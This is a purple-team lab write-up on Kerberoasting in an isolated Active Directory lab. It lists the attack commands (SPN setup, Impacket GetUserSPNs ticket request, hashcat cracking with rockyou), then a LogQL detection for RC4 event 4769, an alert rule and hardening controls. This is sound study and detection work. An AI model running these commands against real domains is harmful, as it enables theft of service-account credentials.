# Lab 01 — Kerberoasting (T1558.003)

**Date:** 2026-12-31
**Environment:** Isolated Purple Lab — `lab.internal`
**Attacker:** KALI01 (10.10.128.5) · **Target:** DC01 (10.10.128.2) · **Service account:** `bbrown`
**MITRE ATT&CK:** [T1558.003 — Steal or Forge Kerberos Tickets: Kerberoasting](https://attack.mitre.org/techniques/T1558/003/)

---

## Summary

Kerberoasting abuses a normal feature of Active Directory: any authenticated domain user can request a Kerberos service ticket (TGS) for any account that has a Service Principal Name (SPN). That ticket is encrypted with the service account's password hash, so an attacker can request it, take it offline, and brute-force the password — no elevated access required.

In this lab I made a service account Kerberoastable, requested its ticket from a low-privileged session, cracked the password offline in seconds, then built a detection that fires on the exact signature the attack leaves on the domain controller. I created this lab from the knowledge I received from the PJPT training from TCM Security and decided to expand on that knowledge with my security defense skills.

**Result:** full compromise of the `bbrown` service account, followed by a working high-fidelity detection.

---

## Lab setup

| Host | Role | IP |
|---|---|---|
| DC01 | Domain controller (`lab.internal`) | 10.10.128.2 |
| WS01 / WS02 | Domain workstations | 10.10.128.3 / .4 |
| KALI01 | Attacker | 10.10.128.5 |

Logging: Windows Security log → Grafana Alloy → Loki → Grafana. Auditing for **Audit Kerberos Service Ticket Operations** is enabled on DC01 so that event 4769 is generated.

---

## The attack

### 1. Make an account Kerberoastable

On DC01, I registered an SPN on the `bbrown` account and set a deliberately weak password (one found in `rockyou.txt`) to model a real-world weak service account.

```powershell
setspn -S MSSQLSvc/lab.internal:1433 bbrown
Set-ADAccountPassword -Identity bbrown -Reset -NewPassword (ConvertTo-SecureString "Welcome1" -AsPlainText -Force)
Set-ADUser bbrown -PasswordNeverExpires $true
Get-ADUser -Filter {ServicePrincipalName -like "*"} -Properties ServicePrincipalName | Select-Object Name,ServicePrincipalName
```

`bbrown` now appears in the list of accounts with an SPN — the same enumeration an attacker performs.

![SPN registration and roastable account list](krb-1.png)

### 2. Request the ticket from Kali

From a low-privileged domain session, a single Impacket command requests the TGS and dumps the crackable hash. **Any** authenticated domain account can do this — that is what makes Kerberoasting so dangerous.

```bash
impacket-GetUserSPNs -request -dc-ip 10.10.128.2 lab.internal/Administrator:P@ssword1
```

The returned hash begins `$krb5tgs$23$`, where **23 = RC4 (etype 0x17)** — the weak, offline-crackable encryption type.

![GetUserSPNs returns the RC4 TGS hash](krb-2.png)

### 3. Crack it offline

```bash
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt.gz
```

![hashcat launching against the TGS hash](hashcat-krb-1.png)

The password cracked in about **5 seconds**:

```
$krb5tgs$23$...:Welcome1
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
```

![hashcat recovers the password Welcome1](hashcat-krb-2.png)

---

## Detection

The domain controller logs **Event ID 4769** (A Kerberos service ticket was requested) for every TGS request. The high-fidelity Kerberoasting signal is a 4769 using **RC4 encryption (TicketEncryptionType `0x17`)** for a *user* service account.

The raw event on DC01 shows everything: `ServiceName` = `bbrown`, `TicketEncryptionType` = `0x17`, and the request originating from the Kali box (`::ffff:10.10.128.5`).

![Raw 4769 event in Grafana](krb-grafana-1.png)

### Detection query (LogQL)

```logql
{job="windows-security", host="DC01"} | json | event_id=`4769`
  | line_format "{{.event_data}}"
  |~ "TicketEncryptionType'>0x17<"
  != "krbtgt"
  !~ "ServiceName'>[^<]+\\$<"
```

The exclusions remove normal noise: `krbtgt` and machine accounts (ending in `$`) generate routine 4769 events. What remains is RC4 service-ticket requests for user accounts — the roast.

![Detection query isolating the roast — Total: 1](krb-grafana-2.png)

![Matched event with TicketEncryptionType 0x17 highlighted](krb-grafana-3.png)

### Why this detection is strong in 2026

Microsoft's 2026 Kerberos hardening (CVE-2026-20833) moves domain controllers to issue **AES** service tickets by default. On a patched environment, legitimate RC4 service-ticket requests should be rare — so an RC4 (0x17) TGS request now stands out *more* than it used to. A single RC4 request for a user service account is a reliable, low-noise indicator.

**Tuning / false positives:** legacy applications or appliances that still request RC4 can trip this. Baseline the normal RC4-requesting accounts in the environment and allowlist them, or alert on first-seen requester-to-service pairs.

### Alert

A Grafana alert on this query (condition: count above 0 over 5 minutes) turns the detection into a notification.

```logql
sum(count_over_time(
  {job="windows-security", host="DC01"} | json | event_id=`4769`
  | line_format "{{.event_data}}"
  |~ "TicketEncryptionType'>0x17<" != "krbtgt" !~ "ServiceName'>[^<]+\\$<"
  [5m]
)) > 0
```

---

## The fix

| Control | Effect |
|---|---|
| **Strong service-account passwords (25+ chars)** or **Group Managed Service Accounts (gMSA)** | Makes offline cracking infeasible even if the ticket is captured. The single most effective control. |
| **Enforce AES, disable RC4** for service accounts (`msDS-SupportedEncryptionTypes`) | Removes the weak encryption the attack depends on. |
| **Least privilege** | `bbrown` was a member of *Group Policy Creator Owners* — a service account should not hold privileged group membership. |
| **Monitor 4769 RC4 requests** | The detection above — catch the attempt even if the password is strong. |

> _Fix validation screenshot to be added after re-running the roast against a hardened account (strong password → crack fails within the wordlist run)._

---

## Lessons learned

- Kerberoasting needs **no special privileges** — any domain user can request the ticket. The weak link is the service account password, not the attacker's access level.
- **Encryption type is everything.** RC4 (0x17) is crackable offline; forcing AES removes the easy path and makes any remaining RC4 request a clean detection signal.
- Defenders should think in **requester-to-service pairs**: who asked for which service ticket, with what encryption, from where. That framing turned one noisy event ID into a precise detection.
- The quickest real-world win is **gMSA** for service accounts. It removes the crackable-password problem entirely.
